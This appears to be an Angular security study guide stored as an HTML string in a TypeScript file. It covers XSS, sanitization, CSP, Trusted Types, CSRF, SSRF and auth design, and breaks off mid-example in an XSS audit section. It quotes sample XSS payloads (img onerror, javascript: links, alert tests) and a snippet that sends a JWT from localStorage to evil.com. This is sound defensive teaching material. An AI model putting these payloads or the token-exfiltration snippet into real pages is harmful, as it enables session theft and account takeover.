//- Markup lifted verbatim from 2. angular-security-summary_2.html.
export const HTML = `<div class="container">

<header>
    <h1>Angular Security: XSS + HTTP</h1>
    <p class="subtitle">Simple, problem-based summary. XSS attacks, sanitization, CSP, Trusted Types, CSRF, SSRF. Your doubts clarified.</p>
</header>

<!-- CORE PRINCIPLE -->
<div class="principle">
    <strong>🛡️ Core Security Rule</strong>
    Angular treats <strong>ALL values as untrusted by default</strong>. Any value bound to the DOM (interpolation or property binding) is sanitized before rendering. Templates themselves are trusted — <strong>NEVER build templates by concatenating user input</strong>.
</div>

<!-- QUICK SUMMARY -->
<h2>📌 Quick Summary (Read First)</h2>

<div class="summary-card">
    <h3>🎯 5 Attacks Angular Protects You From</h3>
    <table>
        <tbody><tr>
            <th>Attack</th>
            <th>What It Is</th>
            <th>Angular's Defense</th>
        </tr>
        <tr>
            <td>XSS</td>
            <td>Injecting malicious HTML/JS</td>
            <td>Auto-sanitize all bindings</td>
        </tr>
        <tr>
            <td>Template Injection</td>
            <td>Building templates from user input</td>
            <td>AOT compiler (default)</td>
        </tr>
        <tr>
            <td>CSRF/XSRF</td>
            <td>Attacker uses your login via evil.com</td>
            <td>Double-submit cookie in HttpClient</td>
        </tr>
        <tr>
            <td>XSSI</td>
            <td>Stealing JSON via script tag</td>
            <td>Auto-strip <code>)]}',\\n</code> prefix</td>
        </tr>
        <tr>
            <td>SSRF</td>
            <td>Spoofed headers redirect server</td>
            <td>Validate Host + allowedHosts</td>
        </tr>
    </tbody></table>
</div>

<div class="summary-card">
    <h3>🧠 Mental Model: 3 Layers of Defense</h3>
    <ol>
        <li><strong>Angular Sanitization</strong> — Auto-cleans values in templates (you get this free)</li>
        <li><strong>CSP</strong> — Browser refuses to load malicious scripts (backend sets header)</li>
        <li><strong>Trusted Types</strong> — Browser refuses to accept raw strings in dangerous DOM APIs (backend sets header)</li>
    </ol>
</div>

<div class="summary-card">
    <h3>📋 Dev Action Checklist (Start Here)</h3>
    <ul>
        <li>✅ Use <code>{{ }}</code> for user data (never <code>[innerHTML]</code>)</li>
        <li>✅ Keep AOT compiler on (default in Angular CLI)</li>
        <li>✅ Never call <code>bypassSecurityTrust*</code> on user input</li>
        <li>✅ Store JWT in-memory or httpOnly cookie (NOT localStorage)</li>
        <li>✅ Ask backend team to configure CSP + Trusted Types headers</li>
        <li>✅ Enable XSRF interceptor if using cookie auth</li>
        <li>✅ Configure <code>allowedHosts</code> in <code>angular.json</code> if using SSR</li>
        <li>✅ Update Angular regularly for security patches</li>
    </ul>
</div>

<!-- TOPIC 1: XSS -->
<h2>1. XSS (Cross-Site Scripting)</h2>

<p><strong>What XSS is:</strong> Attacker injects malicious HTML/JavaScript that runs in your users' browsers — stealing sessions, impersonating users, exfiltrating data.</p>

<!-- XSS ATTACK EXAMPLES -->
<div class="concept">
    <div class="concept-title">🎯 How Attackers Sneak Code In</div>

    <p>XSS isn't just <code>&lt;script&gt;</code> tags. Many HTML elements can execute code:</p>

    <div class="attack">
        <strong>Attack 1: img onerror</strong>
        <div class="code-block"><code>&lt;img src="x" onerror="alert('XSS')"&gt;

// Image URL is broken → onerror fires → JS runs
// Attacker steals cookies, redirects, etc.</code></div>
    </div>

    <div class="attack">
        <strong>Attack 2: javascript: URL</strong>
        <div class="code-block"><code>&lt;a href="javascript:stealCookie()"&gt;Click me&lt;/a&gt;

// User clicks → JS runs instead of navigation</code></div>
    </div>

    <div class="attack">
        <strong>Attack 3: Injected script</strong>
        <div class="code-block"><code>userInput = 'Hello &lt;script&gt;alert("hacked")&lt;/script&gt;';
&lt;div [innerHTML]="userInput"&gt;&lt;/div&gt;

// Without Angular sanitization → script runs</code></div>
    </div>
</div>

<!-- 4 Security Contexts -->
<div class="concept">
    <div class="concept-title">🎯 4 Security Contexts (Where Sanitization Happens)</div>

    <table>
        <tbody><tr>
            <th>Context</th>
            <th>Applies To</th>
            <th>Angular Cleans?</th>
        </tr>
        <tr>
            <td>HTML</td>
            <td><code>[innerHTML]</code></td>
            <td>✅ Strips dangerous tags, keeps safe ones</td>
        </tr>
        <tr>
            <td>Style</td>
            <td>CSS bindings</td>
            <td>✅ Removes dangerous CSS</td>
        </tr>
        <tr>
            <td>URL</td>
            <td><code>&lt;a href&gt;</code>, <code>&lt;img src&gt;</code></td>
            <td>✅ Blocks <code>javascript:</code> URLs</td>
        </tr>
        <tr>
            <td>Resource URL</td>
            <td><code>&lt;script src&gt;</code>, <code>&lt;iframe src&gt;</code></td>
            <td>❌ Can't clean — executes code. Blocked or trusted.</td>
        </tr>
    </tbody></table>

    <div class="mindmap">
        <strong>🧠 Remember:</strong>
        Sanitization depends on <em>where</em> the value goes. Same value can be safe in CSS but dangerous in a URL.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Identify all bindings that touch user data → confirm context</li>
            <li>For Resource URL bindings (iframe, script src) → whitelist known-safe sources only</li>
            <li>Never use user input directly in <code>[href]</code>, <code>[src]</code> without validation</li>
        </ul>
    </div>
</div>

<!-- Interpolation vs innerHTML -->
<div class="concept">
    <div class="concept-title">🎯 Interpolation vs innerHTML</div>

    <div class="grid-2">
        <div class="good">
            <div class="code-block"><code>htmlSnippet = '&lt;script&gt;bad()&lt;/script&gt;';

&lt;p&gt;{{ htmlSnippet }}&lt;/p&gt;

// Result on screen:
// &lt;script&gt;bad()&lt;/script&gt;
// (as plain text, never executed)</code></div>
        </div>
        <div class="bad">
            <div class="code-block"><code>htmlSnippet = '&lt;script&gt;bad()&lt;/script&gt;';

&lt;p [innerHTML]="htmlSnippet"&gt;&lt;/p&gt;

// Angular sanitizes it:
// Script removed
// &lt;b&gt; and other safe tags kept</code></div>
        </div>
    </div>

    <div class="mindmap">
        <strong>🧠 Rule:</strong>
        <ul>
            <li><code>{{ value }}</code> = always escaped, safest</li>
            <li><code>[innerHTML]</code> = sanitized but riskier — avoid with user input</li>
        </ul>
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Grep codebase for <code>[innerHTML]</code> → verify each usage is safe</li>
            <li>Replace <code>[innerHTML]</code> with <code>{{ }}</code> if HTML rendering isn't required</li>
            <li>If HTML rendering needed, ensure source is server-owned, not user-controlled</li>
        </ul>
    </div>
</div>

<!-- bypassSecurityTrust -->
<div class="concept">
    <div class="concept-title">🎯 bypassSecurityTrust* (Use With Extreme Care)</div>

    <p>Sometimes you legitimately need to inject a YouTube iframe or trusted HTML. Use <code>DomSanitizer</code>:</p>

    <div class="code-block"><code>private sanitizer = inject(DomSanitizer);

updateVideoUrl(id: string) {
  // You KNOW this is safe (built from your own data)
  const url = 'https://www.youtube.com/embed/' + id;
  this.videoUrl = this.sanitizer.bypassSecurityTrustResourceUrl(url);
}

// Template
&lt;iframe [src]="videoUrl"&gt;&lt;/iframe&gt;</code></div>

    <p><strong>5 bypass methods (one per context):</strong></p>
    <ul>
        <li><code>bypassSecurityTrustHtml</code></li>
        <li><code>bypassSecurityTrustScript</code></li>
        <li><code>bypassSecurityTrustStyle</code></li>
        <li><code>bypassSecurityTrustUrl</code></li>
        <li><code>bypassSecurityTrustResourceUrl</code></li>
    </ul>

    <div class="mindmap">
        <strong>⚠️ Warning:</strong>
        If the value could be attacker-controlled, you just opened an XSS hole. Only bypass values <strong>you built yourself</strong>.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Grep codebase for <code>bypassSecurityTrust</code> → audit every call</li>
            <li>Add comment explaining why each bypass is safe</li>
            <li>Get security team review for bypass in production code</li>
            <li>Build safe URLs from server-provided IDs, not raw user strings</li>
        </ul>
    </div>
</div>

<!-- Direct DOM Access -->
<div class="concept">
    <div class="concept-title">🎯 Never Touch DOM Directly</div>

    <div class="grid-2">
        <div class="bad">
            <div class="code-block"><code>// Bypasses Angular completely
elementRef.nativeElement.innerHTML = userInput;

// Same problem
document.getElementById('msg')
  .innerHTML = userInput;

// NO SANITIZATION</code></div>
        </div>
        <div class="good">
            <div class="code-block"><code>// Angular sanitizes
&lt;div [innerHTML]="content"&gt;&lt;/div&gt;

// Or better — plain text
&lt;div&gt;{{ content }}&lt;/div&gt;</code></div>
        </div>
    </div>

    <div class="mindmap">
        <strong>🧠 Rule:</strong>
        Direct DOM manipulation = bypassing Angular's sanitizer = XSS risk. Always go through templates.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Grep for <code>nativeElement.innerHTML</code>, <code>document.getElementById</code>, <code>document.write</code></li>
            <li>Replace with template bindings or <code>Renderer2</code></li>
            <li>Add ESLint rule to catch direct DOM writes</li>
        </ul>
    </div>
</div>

<!-- AOT Compiler -->
<div class="concept">
    <div class="concept-title">🎯 AOT Compiler (Prevents Template Injection)</div>

    <p><strong>AOT (Ahead-of-Time):</strong> Templates compiled to JS at build time, not in browser.</p>

    <div class="mindmap">
        <strong>🧠 Why:</strong>
        Never build templates dynamically from strings + user data. That's like giving attackers a template editor. AOT is default in Angular CLI — keep it that way.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Verify AOT is enabled in production build (default: yes)</li>
            <li>Never use JIT compiler in production</li>
            <li>Never build dynamic templates from user strings</li>
            <li>For dynamic forms, use FormBuilder API (not template string concatenation)</li>
        </ul>
    </div>
</div>

<!-- CSP -->
<div class="concept">
    <div class="concept-title">🎯 CSP (Content Security Policy) — Second Line of Defense</div>

    <p>HTTP header that restricts what scripts/styles the browser will load, even if XSS slips through.</p>

    <div class="code-block"><code>// Server sends header
Content-Security-Policy:
  default-src 'self';
  script-src 'self';

// Now even if attacker injects:
&lt;script src="evil.com/steal.js"&gt;&lt;/script&gt;

// Browser refuses to load it — evil.com not in allowlist</code></div>

    <p><strong>Configuration:</strong></p>
    <ul>
        <li><strong>Backend/DevOps</strong> sets the CSP header (Nginx, CDN, load balancer)</li>
        <li><strong>Angular side</strong> — usually nothing. Optional: <code>autoCsp: true</code> in <code>angular.json</code></li>
    </ul>

    <div class="mindmap">
        <strong>🧠 Nonce:</strong>
        Random one-time password. Server puts <code>nonce-xyz123</code> in CSP header. Angular tags its own scripts with same nonce. Attacker's scripts don't have it → blocked.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Ask DevOps to add CSP header at web server or CDN</li>
            <li>Set <code>autoCsp: true</code> in <code>angular.json</code> for automatic nonce handling</li>
            <li>Test with strict CSP first in staging, then relax if needed</li>
            <li>Monitor CSP violation reports (browser sends them to your endpoint)</li>
        </ul>
    </div>
</div>

<!-- Trusted Types -->
<div class="concept">
    <div class="concept-title">🎯 Trusted Types — Extra Browser Lock</div>

    <p>Browser refuses to let ANY code write raw strings to dangerous DOM sinks (like <code>innerHTML</code>) unless it goes through an approved "policy."</p>

    <div class="code-block"><code>// Server sends header
Content-Security-Policy:
  trusted-types angular;
  require-trusted-types-for 'script';

// Now even buggy 3rd-party library doing:
element.innerHTML = attackerString;

// Browser blocks it — not just Angular</code></div>

    <div class="mindmap">
        <strong>🧠 Developer Side:</strong>
        Nothing! Angular's sanitizer already produces Trusted-Types-compliant output. You just need the header.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Ask DevOps to add <code>require-trusted-types-for 'script'</code> header</li>
            <li>If using <code>bypassSecurityTrust*</code>, add <code>angular#unsafe-bypass</code> policy</li>
            <li>Audit 3rd-party libraries — they may violate Trusted Types</li>
        </ul>
    </div>
</div>

<!-- CSP vs Trusted Types Table -->
<div class="concept">
    <div class="concept-title">🎯 CSP vs Trusted Types (Doubt #6)</div>

    <table>
        <tbody><tr>
            <th></th>
            <th>CSP</th>
            <th>Trusted Types</th>
        </tr>
        <tr>
            <td><strong>Controls</strong></td>
            <td>Which scripts/styles LOAD</td>
            <td>How code WRITES to dangerous DOM</td>
        </tr>
        <tr>
            <td><strong>Blocks</strong></td>
            <td>External <code>&lt;script src="evil.com"&gt;</code></td>
            <td>Inline <code>el.innerHTML = attackerString</code></td>
        </tr>
        <tr>
            <td><strong>Analogy</strong></td>
            <td>Guest list at the door</td>
            <td>Metal detector at every internal door</td>
        </tr>
    </tbody></table>

    <div class="mindmap">
        <strong>🧠 Use Both:</strong>
        Start with CSP + autoCsp. Add Trusted Types once CSP is stable.
    </div>
</div>

<!-- Server-side XSS -->
<div class="concept">
    <div class="concept-title">🎯 Server-Side XSS (Don't Trust Backend HTML Either)</div>

    <p>If your backend generates HTML with unescaped user input, XSS lands BEFORE Angular even runs.</p>

    <div class="attack">
        <strong>Example:</strong>
        Node/Express inserts <code>req.body.comment</code> raw into HTML. Attacker submits a script tag as their comment. It executes for every visitor.
    </div>

    <div class="mindmap">
        <strong>🧠 Rule:</strong>
        Use a templating language that auto-escapes. Never build Angular templates on the server.
    </div>
</div>

<!-- ============================================ -->
<!-- TOPIC 2: HTTP LEVEL VULNERABILITIES -->
<!-- ============================================ -->
<h2>2. HTTP-Level Vulnerabilities</h2>

<!-- CSRF -->
<div class="concept">
    <div class="concept-title">🎯 CSRF/XSRF (Cross-Site Request Forgery)</div>

    <p><strong>What:</strong> Attacker tricks user's browser into making requests using their existing login.</p>

    <div class="attack">
        <strong>Attack flow:</strong>
        <ol>
            <li>User is logged into <code>bank.com</code> (cookie set)</li>
            <li>User visits <code>evil.com</code></li>
            <li><code>evil.com</code> sends: <code>POST bank.com/transfer</code></li>
            <li>Browser auto-attaches bank.com cookies → server thinks it's legit</li>
        </ol>
    </div>

    <p><strong>Solution: Double-submit cookie pattern</strong></p>
    <div class="code-block"><code>1. Server sets: Set-Cookie: XSRF-TOKEN=random123
   (JavaScript-readable, only your domain can read)

2. Angular HttpClient auto-reads cookie, adds header:
   X-XSRF-TOKEN: random123

3. Server verifies cookie === header
   → If yes: legit request
   → If no: reject (evil.com can't read the cookie!)</code></div>

    <p><strong>Configuration:</strong></p>
    <div class="code-block"><code>// Custom names (if backend uses different)
provideHttpClient(
  withXsrfConfiguration({
    cookieName: 'CUSTOM_XSRF_TOKEN',
    headerName: 'X-Custom-Xsrf-Header'
  })
)

// Or disable entirely
provideHttpClient(withNoXsrfProtection())</code></div>

    <div class="mindmap">
        <strong>🧠 Only Mutating Requests:</strong>
        POST/PUT/DELETE get the header. GET/HEAD don't (they can't change server state).
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Verify backend sets <code>XSRF-TOKEN</code> cookie on login/first GET</li>
            <li>Verify backend validates <code>X-XSRF-TOKEN</code> header on POST/PUT/DELETE</li>
            <li>If cookie/header names differ → use <code>withXsrfConfiguration</code></li>
            <li>Multiple apps on same domain? → give each unique cookie name</li>
            <li>Test XSRF flow end-to-end in staging</li>
        </ul>
    </div>
</div>

<!-- SSRF -->
<div class="concept">
    <div class="concept-title">🎯 SSRF (Server-Side Request Forgery)</div>

    <p><strong>What:</strong> Attacker sends malicious headers (like <code>X-Forwarded-Host: evil.com</code>) to make your server contact attacker's URLs or accept wrong hosts.</p>

    <p><strong>Angular's protection: allowedHosts</strong></p>
    <div class="code-block"><code>// angular.json
"security": {
  "allowedHosts": [
    "example.com",
    "*.example.com"  // wildcards allowed
  ]
}

// Only these hostnames accepted → others get 400</code></div>

    <p><strong>Trusted Proxy Headers</strong> (when behind load balancer):</p>
    <div class="code-block"><code>const nodeAppEngine = new AngularNodeAppEngine({
  trustProxyHeaders: true // trust X-Forwarded-* headers
});

// Only enable if behind a TRUSTED proxy that validates these
// Otherwise attackers can spoof them</code></div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Add <code>allowedHosts</code> in <code>angular.json</code> for SSR builds</li>
            <li>NEVER use <code>*</code> in allowedHosts unless behind proxy that validates</li>
            <li>Enable <code>trustProxyHeaders</code> ONLY if load balancer strips/validates them</li>
            <li>Coordinate with DevOps on which headers proxy sets</li>
        </ul>
    </div>
</div>

<!-- XSSI -->
<div class="concept">
    <div class="concept-title">🎯 XSSI (Cross-Site Script Inclusion)</div>

    <p><strong>Old attack:</strong> Attacker includes your JSON API via <code>&lt;script&gt;</code> tag, hijacks response.</p>

    <p><strong>Angular's automatic protection:</strong></p>
    <ul>
        <li>Server prefixes JSON with <code>)]}',\\n</code></li>
        <li>Angular's HttpClient auto-strips it before parsing</li>
        <li>Attacker's <code>&lt;script&gt;</code> can't parse the prefix → attack fails</li>
    </ul>

    <div class="mindmap">
        <strong>🧠 You do nothing.</strong> Just make sure your backend uses this convention.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Verify backend prefixes JSON responses with <code>)]}',\\n</code></li>
            <li>Angular HttpClient auto-strips it — no client code needed</li>
        </ul>
    </div>
</div>

<!-- ============================================ -->
<!-- YOUR DOUBTS -->
<!-- ============================================ -->
<h2>3. Your Doubts Clarified</h2>

<div class="doubt">
    <div class="doubt-q">Q1: How does XSS attack work? (img onerror, javascript: URLs)</div>
    <p>Attacker input gets rendered as real HTML instead of plain text. Then browser executes it.</p>
    <div class="code-block"><code>&lt;img src="x" onerror="alert('XSS')"&gt;
// x doesn't exist → onerror fires → JS runs

&lt;a href="javascript:stealSession()"&gt;Click&lt;/a&gt;
// User clicks → JS runs instead of navigating</code></div>
    <p>Attacker can then perform actions as the logged-in user (transfer money, delete data, etc.).</p>
</div>

<div class="doubt">
    <div class="doubt-q">Q2: What if we DON'T call bypassSecurityTrustResourceUrl for iframe?</div>
    <div class="code-block"><code>// Without bypass
&lt;iframe [src]="navState.url"&gt;&lt;/iframe&gt;

// Angular sees iframe src = Resource URL context
// Can't sanitize (URL might load executable code)
// → Blocks it entirely
// → Iframe loads nothing
// → Console warning: "unsafe value used in a resource URL context"</code></div>
    <p><strong>Fix:</strong> Only bypass if you built the URL yourself (safe source).</p>
</div>

<div class="doubt">
    <div class="doubt-q">Q3: Why XSRF cookie when we have JWT?</div>
    <table>
        <tbody><tr>
            <th>Auth Type</th>
            <th>XSRF Needed?</th>
        </tr>
        <tr>
            <td>Cookie-based auth</td>
            <td>✅ YES — browser auto-sends cookies (vulnerable)</td>
        </tr>
        <tr>
            <td>JWT in Authorization header</td>
            <td>❌ NO — browser doesn't auto-attach headers</td>
        </tr>
        <tr>
            <td>JWT in httpOnly cookie</td>
            <td>✅ YES — same problem as regular cookies</td>
        </tr>
    </tbody></table>
    <div class="mindmap">
        <strong>🧠 Rule:</strong>
        XSRF protection needed only when browser <em>automatically</em> sends the credential (cookies). JWT in header is manually attached by your JS, so evil.com can't do it (thanks to Same-Origin Policy).
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q4: If JWT is httpOnly (readonly), how does Angular read/update it? Auth interceptor design?</div>
    <p><strong>Key point:</strong> If JWT is in <code>httpOnly</code> cookie, Angular <strong>CANNOT read it</strong>. That's the security benefit — XSS can't steal it.</p>
    <p><strong>How it works:</strong></p>
    <ol>
        <li>Login → server sets <code>Set-Cookie: jwt=...; HttpOnly; Secure; SameSite=Strict</code></li>
        <li>Every subsequent request → browser auto-attaches cookie</li>
        <li>Server verifies JWT from cookie</li>
        <li>Server can refresh by setting new cookie in response</li>
        <li>Logout → server sends <code>Set-Cookie: jwt=; Max-Age=0</code></li>
    </ol>

    <p><strong>Interceptor design (httpOnly cookie approach):</strong></p>
    <div class="code-block"><code>// Only needed for: withCredentials + XSRF
export const authInterceptor: HttpInterceptorFn = (req, next) =&gt; {
  const authReq = req.clone({
    withCredentials: true  // Sends httpOnly cookie automatically
  });
  return next(authReq);
};

// Also enable XSRF (since we're cookie-based)
provideHttpClient(
  withInterceptors([authInterceptor]),
  withXsrfConfiguration({ cookieName: 'XSRF-TOKEN' })
);</code></div>

    <p><strong>Alternative: JWT in memory (readable by JS)</strong></p>
    <div class="code-block"><code>// AuthService keeps JWT in memory (not localStorage!)
export class AuthService {
  private token: string | null = null;

  setToken(t: string) { this.token = t; }
  getToken() { return this.token; }
}

// Interceptor adds it to header
export const authInterceptor: HttpInterceptorFn = (req, next) =&gt; {
  const auth = inject(AuthService);
  const token = auth.getToken();
  if (token) {
    req = req.clone({
      setHeaders: { Authorization: \`Bearer \${token}\` }
    });
  }
  return next(req);
};</code></div>
</div>

<div class="doubt">
    <div class="doubt-q">Q5: Bad vs Good Auth Interceptor</div>

    <div class="grid-2">
        <div class="bad">
            <div class="code-block"><code>// ❌ Store JWT in localStorage
localStorage.setItem('jwt', token);

// XSS can steal it easily:
&lt;script&gt;
  fetch('evil.com', {
    body: localStorage.getItem('jwt')
  });
&lt;/script&gt;</code></div>
        </div>
        <div class="good">
            <div class="code-block"><code>// ✅ Option A: In-memory only
class AuthService {
  private token: string | null = null;
}

// ✅ Option B: httpOnly cookie
// Server sets, browser sends automatically
// JS can't read → XSS-safe</code></div>
        </div>
    </div>

    <div class="mindmap">
        <strong>🧠 Priority Rules:</strong>
        <ul>
            <li>Never put JWT in localStorage/sessionStorage (XSS-readable)</li>
            <li>Prefer httpOnly cookies with CSRF protection</li>
            <li>Or keep JWT in-memory (lost on refresh, use refresh tokens)</li>
            <li>Always use HTTPS + Secure + SameSite=Strict</li>
        </ul>
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO (Auth Interceptor):</strong>
        <ul>
            <li>Choose token storage: httpOnly cookie (recommended) OR in-memory service</li>
            <li>NEVER use localStorage/sessionStorage for JWT</li>
            <li>Interceptor: add <code>Authorization: Bearer</code> header (in-memory) OR <code>withCredentials: true</code> (cookie)</li>
            <li>Handle 401 → clear token → redirect to login</li>
            <li>Implement refresh token flow (silent renewal before expiry)</li>
            <li>Skip interceptor for auth endpoints (login/refresh) to avoid infinite loops</li>
        </ul>
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q6: CSP vs Trusted Types — Simple Difference</div>
    <table>
        <tbody><tr>
            <th>Question</th>
            <th>Answer</th>
        </tr>
        <tr>
            <td>What CSP blocks</td>
            <td>Loading external malicious scripts (<code>&lt;script src="evil.com"&gt;</code>)</td>
        </tr>
        <tr>
            <td>What Trusted Types blocks</td>
            <td>Any code writing raw strings to <code>innerHTML</code> etc.</td>
        </tr>
        <tr>
            <td>Analogy CSP</td>
            <td>Bouncer at the door (guest list)</td>
        </tr>
        <tr>
            <td>Analogy Trusted Types</td>
            <td>Metal detector inside (even guests can't carry weapons)</td>
        </tr>
        <tr>
            <td>Who configures</td>
            <td>Both = Backend/DevOps sets HTTP headers</td>
        </tr>
    </tbody></table>
</div>

<!-- ============================================ -->
<!-- ARCHITECTURE & DIAGNOSTIC -->
<!-- ============================================ -->
<h2>4. Architecture Design Questions</h2>

<div class="doubt">
    <div class="doubt-q">Q7 (Arch): Design a complete secure auth system for an Angular app</div>

    <p><strong>Architecture Layers:</strong></p>
    <div class="code-block"><code>[Browser]                    [Backend]                    [Auth Server]
   │                            │                            │
   │─ Login (username/pwd) ────►│                            │
   │                            │─ Verify credentials ──────►│
   │                            │◄─── Access + Refresh ──────│
   │                            │                            │
   │◄── Set-Cookie: jwt          │
   │    (httpOnly, Secure,       │
   │     SameSite=Strict)        │
   │                            │
   │─ API request + cookie ────►│
   │◄── XSRF-TOKEN cookie ──────│
   │                            │
   │─ Next request:              │
   │   Cookie + X-XSRF-TOKEN ──►│─ Verify JWT + XSRF ───────►
   │                            │
   │─ Refresh (before expiry) ─►│─ Rotate refresh token ────►
   │◄── New access token ───────│</code></div>

    <p><strong>Design Decisions:</strong></p>
    <table>
        <tbody><tr>
            <th>Concern</th>
            <th>Design</th>
        </tr>
        <tr>
            <td>Where to store JWT?</td>
            <td>httpOnly cookie (safer than localStorage)</td>
        </tr>
        <tr>
            <td>How to prevent CSRF?</td>
            <td>Double-submit XSRF token + SameSite=Strict</td>
        </tr>
        <tr>
            <td>Token expiry?</td>
            <td>Access: 15 min, Refresh: 7 days</td>
        </tr>
        <tr>
            <td>Refresh strategy?</td>
            <td>Silent renewal before expiry (interceptor)</td>
        </tr>
        <tr>
            <td>Logout?</td>
            <td>Server clears cookie + invalidates refresh token</td>
        </tr>
        <tr>
            <td>Concurrent tabs?</td>
            <td>BroadcastChannel to sync auth state</td>
        </tr>
    </tbody></table>

    <div class="action-items">
        <strong>📋 Implementation Checklist:</strong>
        <ul>
            <li>AuthService — login/logout/refresh</li>
            <li>AuthInterceptor — adds credentials, handles 401</li>
            <li>AuthGuard — protects routes</li>
            <li>Refresh interceptor — auto-renews before expiry</li>
            <li>Role-based directive — <code>*appHasRole="'admin'"</code></li>
        </ul>
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q8 (Arch): Multi-tenant SaaS security architecture</div>

    <p><strong>Scenario:</strong> Your Angular app serves 100+ companies. Each tenant has different users, data, and permissions. How do you prevent tenant A from seeing tenant B's data?</p>

    <p><strong>Key Design Points:</strong></p>
    <ol>
        <li><strong>Tenant identity in JWT</strong> — Include <code>tenantId</code> in JWT claims, server validates every request</li>
        <li><strong>Subdomain isolation</strong> — <code>acme.app.com</code> vs <code>globex.app.com</code> — separate cookie scopes</li>
        <li><strong>CSP per tenant</strong> — Allow tenant-specific resources without cross-contamination</li>
        <li><strong>Strict CORS</strong> — Server validates <code>Origin</code> header matches tenant</li>
        <li><strong>Route guards</strong> — Verify user belongs to requested tenant</li>
        <li><strong>API-level filtering</strong> — Never rely on frontend filtering for tenant data</li>
    </ol>

    <div class="mindmap">
        <strong>🧠 Rule:</strong>
        Frontend enforces UX (hiding buttons). Backend enforces security (tenant data filtering). Never trust the client.
    </div>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Add tenant guard: verify user's tenantId matches route</li>
            <li>Interceptor: reject responses with wrong tenantId</li>
            <li>Configure CSP per tenant if needed</li>
            <li>Never store tenant data in shared localStorage</li>
        </ul>
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q9 (Arch): Should security be at frontend or backend?</div>

    <table>
        <tbody><tr>
            <th>Concern</th>
            <th>Frontend Role</th>
            <th>Backend Role (Source of Truth)</th>
        </tr>
        <tr>
            <td>Authentication</td>
            <td>UX only (login form, logout button)</td>
            <td>Verify credentials, issue tokens</td>
        </tr>
        <tr>
            <td>Authorization</td>
            <td>Hide buttons for UX</td>
            <td>Enforce access on every API</td>
        </tr>
        <tr>
            <td>Input Validation</td>
            <td>UX feedback (client validators)</td>
            <td>Real validation (server validators)</td>
        </tr>
        <tr>
            <td>Rate Limiting</td>
            <td>Debounce UI (UX)</td>
            <td>Actual rate limiting per user</td>
        </tr>
        <tr>
            <td>Data Filtering</td>
            <td>UX (search, sort)</td>
            <td>Return only permitted data</td>
        </tr>
    </tbody></table>

    <div class="mindmap">
        <strong>🧠 Golden Rule:</strong>
        Never trust the client. Every check on the frontend must be duplicated on the backend. Frontend is for UX, backend is for security.
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q10 (Arch): OAuth 2.0 / OpenID Connect integration for enterprise SSO</div>

    <p><strong>Flow (Authorization Code + PKCE):</strong></p>
    <div class="code-block"><code>1. User clicks "Login with SSO"
2. Angular redirects to Identity Provider (Okta, Auth0, Azure AD)
3. User authenticates with IDP
4. IDP redirects back with authorization code
5. Angular exchanges code + PKCE verifier for tokens
6. Store access token in memory, refresh token in httpOnly cookie
7. Use access token in Authorization header for API calls
8. Silent refresh when access token near expiry</code></div>

    <p><strong>Why PKCE?</strong> Prevents authorization code interception attacks. Required for SPAs (no client secret).</p>

    <div class="action-items">
        <strong>📋 Dev TODO:</strong>
        <ul>
            <li>Use library: <code>angular-oauth2-oidc</code> or <code>msal-angular</code> (don't roll your own)</li>
            <li>Configure PKCE (never use Implicit Flow — deprecated)</li>
            <li>Store tokens carefully (in-memory or httpOnly cookie)</li>
            <li>Handle silent renewal via hidden iframe or refresh token</li>
            <li>Test logout across all tabs (BroadcastChannel)</li>
        </ul>
    </div>
</div>

<div class="doubt">
    <div class="doubt-q">Q11 (Arch): Handling 3rd-party scripts (analytics, chat widgets) securely</div>

    <p><strong>Problem:</strong> Google Analytics, Intercom, Sentry — each is a script loaded from external domain. Any of them getting compromised = XSS in your app.</p>

    <p><strong>Mitigation Strategy:</strong></p>
    <ol>
        <li><strong>Subresource Integrity (SRI)</strong> — Add <code>integrity</code> hash to script tags</li>
        <li><strong>CSP allowlist</strong> — Only allow known domains in <code>script-src</code></li>
        <li><strong>Isolate in iframe</strong> — For risky widgets (chat, forms) — sandbox attribute</li>
        <li><strong>Lazy load</strong> — Load only when needed, reduces attack surface</li>
        <li><strong>Audit regularly</strong> — Review which scripts are loaded, remove unused</li>
    </ol>

    <div class="code-block"><code>&lt;!-- SRI example --&gt;
&lt;script
  src="https://cdn.example.com/lib.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"&gt;
&lt;/script&gt;

&lt;!-- If script is tampered with → hash mismatch → browser blocks it --&gt;</code></div>
</div>

<!-- ============================================ -->
<!-- DIAGNOSTIC QUESTIONS -->
<!-- ============================================ -->
<h2>5. Diagnostic / Troubleshooting Questions</h2>

<div class="doubt">
    <div class="doubt-q">Q12 (Diagnostic): How do you audit an existing Angular app for XSS?</div>

    <p><strong>Audit Steps:</strong></p>
    <ol>
        <li><strong>Grep for danger zones:</strong>
            <div class="code-block"><code># Find risky bindings
grep -r "innerHTML" src/
grep -r "bypassSecurityTrust" src/
grep -r "nativeElement" src/
grep -r "document\\." src/
grep -r "eval(" src/</code></div>
        </li>
        <li><strong>Check every bypass call</strong> — Is the source safe?</li>
        <li><strong>Review all URL bindings</strong> — <code>[href]</code>, <code>[src]</code> from user data</li>
        <li><strong>Test with malicious payloads</strong>:
            <div class="code-block"><code>&lt;script&gt;alert(1)&lt;/script&gt;
&lt;img src=x onerror=alert(1)&gt;
